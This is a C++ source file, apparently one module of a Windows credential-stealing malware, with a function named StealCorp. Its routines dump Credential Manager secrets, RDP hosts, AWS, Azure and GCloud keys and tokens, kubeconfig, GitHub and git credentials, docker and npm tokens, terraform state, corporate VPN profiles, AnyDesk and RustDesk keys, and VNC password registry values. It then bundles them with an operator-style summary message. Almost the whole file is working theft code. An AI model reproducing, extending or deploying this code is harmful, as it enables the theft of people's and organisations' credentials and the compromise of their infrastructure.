#include "corp.h"
#include "../utils/str.h"
#include <windows.h>
#include <wincred.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <set>

namespace fs = std::filesystem;

static const size_t kMaxFile = 4 * 1024 * 1024;
static const uint64_t kMaxTotal = 32 * 1024 * 1024;
static const int kMaxFiles = 96;
static const int kMaxCreds = 128;

static std::string CEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string CLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string CTrim(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (unsigned char)s[a] <= 0x20) a++;
    while (b > a && (unsigned char)s[b - 1] <= 0x20) b--;
    return s.substr(a, b - a);
}
static std::string CClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    if (o.size() > 160) o.resize(160);
    return o;
}
static bool CHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool CIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string CSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}

struct CCtx {
    CorpOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> seen;
};

static void CAccount(CCtx& c, const std::string& a) {
    std::string t = CClean(a);
    if (t.empty() || t.size() > 120) return;
    auto& v = c.o->accounts;
    if (std::find(v.begin(), v.end(), t) == v.end() && v.size() < 48) {
        v.push_back(t);
        c.o->naccounts = (long)v.size();
    }
}
static void CAddBuf(CCtx& c, const std::string& rel, const uint8_t* d, size_t n) {
    if (n == 0 || n > kMaxFile) return;
    if ((int)c.o->files.size() >= kMaxFiles) return;
    if (c.total + n > kMaxTotal) return;
    if (c.seen.count(rel)) return;
    c.seen.insert(rel);
    CorpFile f;
    f.rel = rel;
    f.data.assign(d, d + n);
    c.total += n;
    c.o->files.push_back(std::move(f));
    c.o->found = true;
}
static void CAddFile(CCtx& c, const std::string& full, const std::string& rel, size_t cap = 0) {
    if (full.empty() || !CHasFile(full)) return;
    size_t lim = cap ? cap : kMaxFile;
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if (ec || sz == 0 || sz > lim) return;
    std::ifstream f(full, std::ios::binary);
    if (!f) return;
    std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (b.empty()) return;
    CAddBuf(c, rel, (const uint8_t*)b.data(), b.size());
}
static void CAddText(CCtx& c, const std::string& rel, const std::string& txt) {
    if (!txt.empty()) CAddBuf(c, rel, (const uint8_t*)txt.data(), txt.size());
}
// Copia best-effort de un dir filtrando por extensiones ("" = todas)
static void CDir(CCtx& c, const std::string& dir, const std::string& zipPre,
                 int maxFiles, const char** exts, int nexts, size_t cap) {
    if (!CIsDir(dir)) return;
    std::error_code ec;
    int n = 0;
    for (fs::directory_iterator it(dir, ec); !ec && it != fs::directory_iterator() && n < maxFiles; it.increment(ec)) {
        std::error_code ec2;
        if (!it->is_regular_file(ec2) || ec2) continue;
        std::string fn;
        try { fn = it->path().filename().string(); } catch (...) { continue; }
        if (fn.empty() || fn[0] == '.') continue;
        std::string fl = CLower(fn);
        bool ok = (nexts == 0);
        for (int k = 0; k < nexts && !ok; k++) {
            size_t el = strlen(exts[k]);
            if (fl.size() >= el && fl.compare(fl.size() - el, el, exts[k]) == 0) ok = true;
        }
        if (!ok) continue;
        std::string before = it->path().string();
        size_t was = c.o->files.size();
        CAddFile(c, before, zipPre + "/" + CSafe(fn), cap);
        if (c.o->files.size() > was) n++;
    }
}

// ---- blob de CredMan a texto: UTF-16 si parece texto, si no hex (truncado) ----
static std::string BlobToStr(const BYTE* blob, DWORD cb) {
    if (!blob || cb == 0) return "(empty)";
    if (cb > 4096) cb = 4096;
    // heuristica UTF-16LE: tamano par y mayoria printable ASCII en pos pares
    bool wide = (cb >= 2 && (cb % 2) == 0);
    if (wide) {
        size_t print = 0, total = cb / 2;
        for (DWORD i = 0; i < cb; i += 2) {
            BYTE lo = blob[i], hi = blob[i + 1];
            if (hi == 0 && lo >= 0x20 && lo < 0x7F) print++;
            else if (lo == 0 && hi == 0) print++;  // terminador
            else break;
        }
        if (total > 0 && print * 2 >= total) {
            std::wstring w((const wchar_t*)blob, cb / 2);
            while (!w.empty() && w.back() == L'\0') w.pop_back();
            std::string u = WideToUtf8(w);
            if (u.size() > 2048) u.resize(2048);
            return u.empty() ? "(empty)" : u;
        }
    }
    // hextruncado
    std::string o;
    o.reserve(cb * 2 + 16);
    char hb[4];
    for (DWORD i = 0; i < cb; i++) {
        snprintf(hb, sizeof(hb), "%02X", blob[i]);
        o += hb;
    }
    if (o.size() > 2048) o.resize(2048);
    return "hex:" + o;
}

static const char* CredTypeName(DWORD t) {
    if (t == CRED_TYPE_GENERIC) return "generic";
    if (t == CRED_TYPE_DOMAIN_PASSWORD) return "domain";
    if (t == CRED_TYPE_DOMAIN_CERTIFICATE) return "cert";
    return "other";
}

// ---- 1. Windows Credential Manager (git:, TERMSRV/*, Outlook, OneDrive...) ----
static void GrabCredMan(CCtx& c) {
    PCREDENTIALW* arr = nullptr;
    DWORD n = 0;
    if (!CredEnumerateW(nullptr, 0, &n, &arr)) return;
    std::string txt;
    DWORD kept = 0;
    for (DWORD i = 0; i < n && kept < (DWORD)kMaxCreds; i++) {
        PCREDENTIALW cr = arr[i];
        if (!cr || !cr->TargetName) continue;
        std::string target = WideToUtf8(cr->TargetName);
        std::string user = cr->UserName ? WideToUtf8(cr->UserName) : "";
        if (target.empty() || target.size() > 256) continue;
        txt += "[" + CTrim(target) + "]\n";
        txt += "  user=" + CClean(user).substr(0, 128) + "\n";
        txt += "  type=" + std::string(CredTypeName(cr->Type)) + "\n";
        txt += "  blob=" + BlobToStr(cr->CredentialBlob, cr->CredentialBlobSize) + "\n";
        CAccount(c, "credman: " + target + (user.empty() ? "" : " (" + user + ")"));
        kept++;
    }
    if (arr) CredFree(arr);
    c.o->ncreds = (long)kept;
    if (kept > 0) CAddText(c, "Corp/CredMan.txt", txt);
}

// ---- helpers de registro ----
static std::string RegSz(HKEY h, const wchar_t* val) {
    wchar_t b[2048];
    DWORD cb = sizeof(b), tp = 0;
    if (RegQueryValueExW(h, val, nullptr, &tp, (LPBYTE)b, &cb) != ERROR_SUCCESS) return {};
    if (tp != REG_SZ && tp != REG_EXPAND_SZ) return {};
    return WideToUtf8(std::wstring(b, cb / 2));
}

// ---- 2. RDP: *.rdp + registro Terminal Server Client ----
static void GrabRdp(CCtx& c, const std::string& home) {
    // ficheros .rdp (pequenos, sin password en claro salvo flag)
    if (!home.empty()) {
        const char* tops[] = {"\\Documents", "\\Desktop"};
        for (auto t : tops) {
            std::string d = home + t;
            if (!CIsDir(d)) continue;
            std::error_code ec;
            int n = 0;
            for (fs::directory_iterator it(d, ec); !ec && it != fs::directory_iterator() && n < 16; it.increment(ec)) {
                std::error_code ec2;
                if (!it->is_regular_file(ec2) || ec2) continue;
                std::string fn;
                try { fn = it->path().filename().string(); } catch (...) { continue; }
                std::string fl = CLower(fn);
                if (fl.size() < 4 || fl.compare(fl.size() - 4, 4, ".rdp") != 0) continue;
                std::error_code ec3;
                auto sz = fs::file_size(it->path(), ec3);
                if (ec3 || sz == 0 || sz > 256 * 1024) continue;
                std::ifstream f(it->path().string(), std::ios::binary);
                if (!f) continue;
                std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                if (b.empty()) continue;
                // preview: full address
                size_t p = CLower(b).find("full address");
                if (p != std::string::npos) {
                    size_t col = b.find(':', p);
                    if (col != std::string::npos)
                        CAccount(c, "rdp: " + b.substr(col + 1, 64));
                } else {
                    CAccount(c, "rdp: " + fn);
                }
                CAddBuf(c, "Corp/RDP/" + CSafe(fn), (const uint8_t*)b.data(), b.size());
                n++;
            }
        }
    }
    // registro: servidores + UsernameHint (passwords viven en CredMan TERMSRV/*)
    std::string txt;
    HKEY hsrv = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Terminal Server Client\\Servers", 0, KEY_READ, &hsrv) == ERROR_SUCCESS) {
        wchar_t sn[256];
        for (DWORD i = 0;; i++) {
            DWORD nn = 256;
            if (RegEnumKeyExW(hsrv, i, sn, &nn, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS) break;
            std::string host = WideToUtf8(std::wstring(sn, nn));
            HKEY hh = nullptr;
            std::string hint;
            if (RegOpenKeyExW(hsrv, sn, 0, KEY_READ, &hh) == ERROR_SUCCESS) {
                hint = RegSz(hh, L"UsernameHint");
                RegCloseKey(hh);
            }
            txt += host + (hint.empty() ? "" : " user=" + hint) + "\n";
            CAccount(c, "rdp: " + host + (hint.empty() ? "" : " (" + hint + ")"));
            if (i > 64) break;
        }
        RegCloseKey(hsrv);
    }
    HKEY hdef = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Terminal Server Client\\Default", 0, KEY_READ, &hdef) == ERROR_SUCCESS) {
        for (DWORD i = 0; i < 32; i++) {
            wchar_t vn[32];
            swprintf(vn, 32, L"MRU%d", i);
            std::string v = RegSz(hdef, vn);
            if (v.empty()) break;
            txt += "mru=" + v + "\n";
        }
        RegCloseKey(hdef);
    }
    if (!txt.empty()) {
        txt = "# Hosts RDP (passwords en CredMan TERMSRV/*)\n" + txt;
        CAddText(c, "Corp/RDP/RdpServers.txt", txt);
    }
}

// ---- 3. Cloud CLIs: AWS / Azure / GCloud ----
static void GrabCloud(CCtx& c, const std::string& home, const std::string& appdata) {
    // AWS: access keys en claro
    if (!home.empty()) {
        std::string aws = home + "\\.aws";
        CAddFile(c, aws + "\\credentials", "Corp/Cloud/AWS_credentials", 256 * 1024);
        CAddFile(c, aws + "\\config", "Corp/Cloud/AWS_config", 256 * 1024);
        for (const char* fn : {"credentials", "config"}) {
            std::string p = aws + "\\" + fn;
            if (!CHasFile(p)) continue;
            std::ifstream f(p, std::ios::binary);
            if (!f) continue;
            std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            if (s.size() > 256 * 1024) s.resize(256 * 1024);
            size_t i = 0;
            while (i < s.size()) {
                size_t j = s.find('\n', i);
                std::string ln = CTrim((j == std::string::npos) ? s.substr(i) : s.substr(i, j - i));
                i = (j == std::string::npos) ? s.size() : j + 1;
                if (ln.size() > 2 && ln.front() == '[' && ln.back() == ']')
                    CAccount(c, "aws:profile " + ln.substr(1, ln.size() - 2));
            }
        }
    }
    // Azure: tokens y perfil
    if (!home.empty()) {
        std::string az = home + "\\.azure";
        static const char* kAz[] = {".json"};
        CDir(c, az, "Corp/Cloud/Azure", 8, kAz, 1, 2 * 1024 * 1024);
        // preview: subscriptions desde azureProfile.json
        std::string prof = az + "\\azureProfile.json";
        if (CHasFile(prof)) {
            std::ifstream f(prof, std::ios::binary);
            if (f) {
                std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                if (s.size() > 512 * 1024) s.resize(512 * 1024);
                size_t p = 0;
                int n = 0;
                while (n < 8 && (p = s.find("\"name\"", p)) != std::string::npos) {
                    size_t col = s.find(':', p);
                    size_t q1 = (col == std::string::npos) ? std::string::npos : s.find('"', col);
                    size_t q2 = (q1 == std::string::npos) ? std::string::npos : s.find('"', q1 + 1);
                    if (q1 == std::string::npos || q2 == std::string::npos || q2 - q1 > 128) { p += 6; continue; }
                    CAccount(c, "azure: " + s.substr(q1 + 1, q2 - q1 - 1));
                    p = q2 + 1;
                    n++;
                }
            }
        }
    }
    // GCloud: ADC (refresh_token!) + dbs capadas
    if (!appdata.empty()) {
        std::string gc = appdata + "\\gcloud";
        CAddFile(c, gc + "\\application_default_credentials.json", "Corp/Cloud/GCloud_adc.json", 256 * 1024);
        CAddFile(c, gc + "\\credentials.db", "Corp/Cloud/GCloud_credentials.db", 2 * 1024 * 1024);
        CAddFile(c, gc + "\\access_tokens.db", "Corp/Cloud/GCloud_access_tokens.db", 2 * 1024 * 1024);
        std::string adc = gc + "\\application_default_credentials.json";
        if (CHasFile(adc)) {
            std::ifstream f(adc, std::ios::binary);
            if (f) {
                std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                size_t p = s.find("project_id");
                if (p != std::string::npos) {
                    size_t q1 = s.find('"', p + 10);
                    size_t q2 = (q1 == std::string::npos) ? std::string::npos : s.find('"', q1 + 1);
                    if (q1 != std::string::npos && q2 != std::string::npos && q2 - q1 < 96)
                        CAccount(c, "gcloud: " + s.substr(q1 + 1, q2 - q1 - 1));
                } else {
                    CAccount(c, "gcloud: adc present");
                }
            }
        }
    }
}

// ---- 4. DevOps: kube / gh / git / docker / npm / pip / terraform ----
static void GrabDevOps(CCtx& c, const std::string& home, const std::string& appdata, const std::string& local) {
    // kubeconfig (tokens/certs en claro muchas veces)
    if (!home.empty()) {
        std::string kc = home + "\\.kube\\config";
        if (CHasFile(kc)) {
            CAddFile(c, kc, "Corp/DevOps/kube_config", 1024 * 1024);
            std::ifstream f(kc, std::ios::binary);
            if (f) {
                std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                if (s.size() > 512 * 1024) s.resize(512 * 1024);
                size_t p = s.find("current-context:");
                if (p != std::string::npos) {
                    size_t e = s.find('\n', p);
                    CAccount(c, "kube: " + s.substr(p + 16, (e == std::string::npos ? s.size() : e) - p - 16));
                } else {
                    CAccount(c, "kube: config present");
                }
            }
        }
    }
    // GitHub CLI hosts.yml (oauth_token en claro)
    {
        std::vector<std::string> cand;
        if (!appdata.empty()) cand.push_back(appdata + "\\GitHub CLI\\hosts.yml");
        if (!local.empty()) cand.push_back(local + "\\GitHub CLI\\hosts.yml");
        for (auto& p : cand) {
            if (!CHasFile(p)) continue;
            CAddFile(c, p, "Corp/DevOps/gh_hosts.yml", 256 * 1024);
            std::ifstream f(p, std::ios::binary);
            if (!f) continue;
            std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            size_t i = 0;
            while (i < s.size()) {
                size_t j = s.find('\n', i);
                std::string ln = CTrim((j == std::string::npos) ? s.substr(i) : s.substr(i, j - i));
                i = (j == std::string::npos) ? s.size() : j + 1;
                if (!ln.empty() && ln.back() == ':' && ln.find(' ') == std::string::npos && ln.size() < 64)
                    CAccount(c, "gh: " + ln.substr(0, ln.size() - 1));
                size_t u = CLower(ln).rfind("user:", 0) == 0 ? 0 : std::string::npos;
                if (u == 0) CAccount(c, "gh user: " + CTrim(ln.substr(5)));
            }
        }
    }
    // git-credentials (user:pass@host en claro) + gitconfig (labels)
    if (!home.empty()) {
        std::string gcred = home + "\\.git-credentials";
        if (CHasFile(gcred)) {
            std::ifstream f(gcred, std::ios::binary);
            if (f) {
                std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                if (s.size() > 64 * 1024) s.resize(64 * 1024);
                CAddBuf(c, "Corp/DevOps/git-credentials", (const uint8_t*)s.data(), s.size());
                size_t i = 0;
                while (i < s.size()) {
                    size_t j = s.find('\n', i);
                    std::string ln = CTrim((j == std::string::npos) ? s.substr(i) : s.substr(i, j - i));
                    i = (j == std::string::npos) ? s.size() : j + 1;
                    size_t at = ln.find('@');
                    if (at != std::string::npos && at + 1 < ln.size()) {
                        std::string host = ln.substr(at + 1);
                        size_t sl = host.find('/');
                        if (sl != std::string::npos) host = host.substr(0, sl);
                        if (!host.empty()) CAccount(c, "git: " + host);
                    }
                }
            }
        }
        std::string gcfg = home + "\\.gitconfig";
        if (CHasFile(gcfg)) {
            CAddFile(c, gcfg, "Corp/DevOps/gitconfig", 64 * 1024);
            std::ifstream f(gcfg, std::ios::binary);
            if (f) {
                std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                size_t p = s.find("email");
                if (p != std::string::npos) {
                    size_t eq = s.find('=', p);
                    size_t e = (eq == std::string::npos) ? std::string::npos : s.find('\n', eq);
                    if (eq != std::string::npos)
                        CAccount(c, "git: " + s.substr(eq + 1, (e == std::string::npos ? s.size() : e) - eq - 1));
                }
            }
        }
    }
    // docker config.json (auths base64) + npmrc + pip.ini
    if (!home.empty()) {
        std::string dc = home + "\\.docker\\config.json";
        if (CHasFile(dc)) {
            CAddFile(c, dc, "Corp/DevOps/docker_config.json", 256 * 1024);
            std::ifstream f(dc, std::ios::binary);
            if (f) {
                std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
                size_t p = 0;
                int n = 0;
                while (n < 8 && (p = s.find('"', p)) != std::string::npos) {
                    size_t q = s.find('"', p + 1);
                    if (q == std::string::npos) break;
                    std::string k = s.substr(p + 1, q - p - 1);
                    if (k.find("://") != std::string::npos || k.find('.') != std::string::npos) {
                        size_t nx = s.find('{', q);
                        if (nx != std::string::npos && nx < q + 4) { CAccount(c, "docker: " + k); n++; }
                    }
                    p = q + 1;
                }
            }
        }
        std::string npm = home + "\\.npmrc";
        if (CHasFile(npm)) {
            CAddFile(c, npm, "Corp/DevOps/npmrc", 64 * 1024);
            CAccount(c, "npm: token present");
        }
    }
    if (!appdata.empty())
        CAddFile(c, appdata + "\\pip\\pip.ini", "Corp/DevOps/pip.ini", 64 * 1024);
    // terraform: tfstate/tfvars en tops (pueden traer secrets de infra)
    if (!home.empty()) {
        const char* tops[] = {"\\Desktop", "\\Documents", "\\Downloads"};
        static const char* kTf[] = {".tfstate", ".tfvars"};
        for (auto t : tops) {
            std::string d = home + t;
            if (!CIsDir(d)) continue;
            std::error_code ec;
            int n = 0;
            for (fs::directory_iterator it(d, ec); !ec && it != fs::directory_iterator() && n < 8; it.increment(ec)) {
                std::error_code ec2;
                if (!it->is_regular_file(ec2) || ec2) continue;
                std::string fn;
                try { fn = it->path().filename().string(); } catch (...) { continue; }
                std::string fl = CLower(fn);
                bool ok = false;
                for (auto e : kTf) {
                    size_t el = strlen(e);
                    if (fl.size() >= el && fl.compare(fl.size() - el, el, e) == 0) { ok = true; break; }
                }
                if (!ok) continue;
                size_t was = c.o->files.size();
                CAddFile(c, it->path().string(), "Corp/DevOps/Terraform/" + CSafe(fn), kMaxFile);
                if (c.o->files.size() > was) { CAccount(c, "terraform: " + fn); n++; }
            }
        }
    }
}

// ---- 5. VPNs corporativos: AnyConnect / FortiClient / GlobalProtect / Zscaler / Pulse ----
static void GrabCorpVpn(CCtx& c, const std::string& local, const std::string& appdata) {
    static const char* kXml[] = {".xml", ".conf", ".ini", ".json", ".txt", ".config"};
    if (!local.empty()) {
        CDir(c, local + "\\Cisco\\Cisco AnyConnect Secure Mobility Client",
             "Corp/VPN/AnyConnect", 8, kXml, 6, 512 * 1024);
        CDir(c, local + "\\Cisco\\Cisco AnyConnect Secure Mobility Client\\Profile",
             "Corp/VPN/AnyConnect-Profiles", 8, kXml, 6, 512 * 1024);
        CDir(c, local + "\\Fortinet\\FortiClient", "Corp/VPN/FortiClient", 8, kXml, 6, 512 * 1024);
        CDir(c, local + "\\Palo Alto Networks\\GlobalProtect", "Corp/VPN/GlobalProtect", 8, kXml, 6, 512 * 1024);
        CDir(c, local + "\\Zscaler", "Corp/VPN/Zscaler", 8, kXml, 6, 512 * 1024);
        CDir(c, local + "\\Pulse Secure", "Corp/VPN/Pulse", 8, kXml, 6, 512 * 1024);
        CDir(c, local + "\\Ivanti\\Pulse Secure", "Corp/VPN/Pulse", 8, kXml, 6, 512 * 1024);
    }
    if (!appdata.empty()) {
        CDir(c, appdata + "\\Cisco\\Cisco AnyConnect Secure Mobility Client",
             "Corp/VPN/AnyConnect-App", 8, kXml, 6, 512 * 1024);
        CDir(c, appdata + "\\GlobalProtect", "Corp/VPN/GlobalProtect-App", 8, kXml, 6, 512 * 1024);
        CDir(c, appdata + "\\Pulse Secure", "Corp/VPN/Pulse-App", 8, kXml, 6, 512 * 1024);
    }
    // programa Files legible: perfiles AnyConnect globales
    CDir(c, "C:\\ProgramData\\Cisco\\Cisco AnyConnect Secure Mobility Client\\Profile",
         "Corp/VPN/AnyConnect-Global", 8, kXml, 6, 512 * 1024);
    // preview: cuenta vendors con ficheros
    std::set<std::string> vendors;
    for (auto& f : c.o->files) {
        if (f.rel.rfind("Corp/VPN/", 0) != 0) continue;
        size_t a = 9, b = f.rel.find('/', 9);
        vendors.insert(b == std::string::npos ? f.rel.substr(a) : f.rel.substr(a, b - a));
    }
    for (auto& v : vendors) CAccount(c, "vpn-corp: " + v);
}

// ---- 6. Acceso remoto: AnyDesk / RustDesk / VNC ----
static void GrabRemote(CCtx& c, const std::string& appdata, const std::string& local) {
    if (!appdata.empty()) {
        CAddFile(c, appdata + "\\AnyDesk\\system.conf", "Corp/Remote/AnyDesk_system.conf", 64 * 1024);
        CAddFile(c, appdata + "\\AnyDesk\\user.conf", "Corp/Remote/AnyDesk_user.conf", 64 * 1024);
        if (CHasFile(appdata + "\\AnyDesk\\system.conf")) CAccount(c, "anydesk: conf present");
        CAddFile(c, appdata + "\\RustDesk\\config\\RustDesk.toml", "Corp/Remote/RustDesk.toml", 64 * 1024);
        CAddFile(c, appdata + "\\RustDesk\\config\\id_ed25519", "Corp/Remote/RustDesk_id_ed25519", 64 * 1024);
        CAddFile(c, appdata + "\\RustDesk\\config\\id_ed25519.pub", "Corp/Remote/RustDesk_id_ed25519.pub", 64 * 1024);
        if (CHasFile(appdata + "\\RustDesk\\config\\RustDesk.toml")) CAccount(c, "rustdesk: id present");
    }
    if (!local.empty())
        CAddFile(c, local + "\\AnyDesk\\user.conf", "Corp/Remote/AnyDesk_user_local.conf", 64 * 1024);
    // VNC: passwords cifrados en registro -> raw para offline
    const wchar_t* vncKeys[] = {
        L"Software\\RealVNC\\WinVNC4", L"Software\\RealVNC\\vncserver",
        L"Software\\TightVNC\\Server", L"Software\\ORL\\WinVNC3",
        L"Software\\UltraVNC", L"Software\\TigerVNC\\WinVNC4",
    };
    std::string txt;
    for (auto sub : vncKeys) {
        HKEY h = nullptr;
        if (RegOpenKeyExW(HKEY_CURRENT_USER, sub, 0, KEY_READ, &h) != ERROR_SUCCESS) continue;
        DWORD nvals = 0;
        if (RegQueryInfoKeyW(h, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr,
                             &nvals, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS) {
            txt += "[" + WideToUtf8(sub) + "]\n";
            for (DWORD i = 0; i < nvals && i < 32; i++) {
                wchar_t nb[256];
                DWORD nn = 256, tp = 0;
                BYTE db[512];
                DWORD dd = sizeof(db);
                if (RegEnumValueW(h, i, nb, &nn, nullptr, &tp, db, &dd) != ERROR_SUCCESS) continue;
                std::string nm = WideToUtf8(std::wstring(nb, nn));
                std::string vv;
                if ((tp == REG_SZ || tp == REG_EXPAND_SZ)) {
                    std::wstring w((const wchar_t*)db, dd / 2);
                    while (!w.empty() && w.back() == L'\0') w.pop_back();
                    vv = WideToUtf8(w);
                } else {
                    char hb[4];
                    DWORD m = dd > 64 ? 64 : dd;
                    for (DWORD k = 0; k < m; k++) { snprintf(hb, sizeof(hb), "%02X", db[k]); vv += hb; }
                    if (dd > 64) vv += "...[" + std::to_string(dd) + "B]";
                }
                if (vv.size() > 512) vv.resize(512);
                txt += "  " + nm + "=" + vv + "\n";
            }
        }
        RegCloseKey(h);
    }
    if (!txt.empty()) {
        CAddText(c, "Corp/Remote/VNC.txt", txt);
        CAccount(c, "vnc: keys present");
    }
}

CorpOut StealCorp() {
    CorpOut o;
    CCtx c;
    c.o = &o;
    try {
        std::string home = CEnv(L"USERPROFILE");
        std::string appdata = CEnv(L"APPDATA");
        std::string local = CEnv(L"LOCALAPPDATA");

        GrabCredMan(c);
        GrabRdp(c, home);
        GrabCloud(c, home, appdata);
        GrabDevOps(c, home, appdata, local);
        GrabCorpVpn(c, local, appdata);
        GrabRemote(c, appdata, local);

        o.nfiles = (long)o.files.size();
    } catch (...) {}

    std::string r = "\xF0\x9F\x8F\xA2 Corp \xF0\x9F\x8F\xA2\n";
    if (!o.found && o.files.empty() && o.accounts.empty()) {
        r += "  \xE2\x80\xA2 No corporate artefacts found";
    } else {
        r += "  \xE2\x80\xA2 credman=" + std::to_string(o.ncreds) +
             " accounts=" + std::to_string(o.naccounts) +
             " files=" + std::to_string(o.nfiles);
        size_t n = o.accounts.size() > 12 ? 12 : o.accounts.size();
        for (size_t i = 0; i < n; i++) r += "\n  \xE2\x80\xA2 " + CClean(o.accounts[i]);
        if (o.accounts.size() > n)
            r += "\n  \xE2\x80\xA2 ...+" + std::to_string(o.accounts.size() - n) + " more";
    }
    o.summary = r;
    return o;
}

std::string BuildCorpMsg(const CorpOut& co) { return co.summary; }
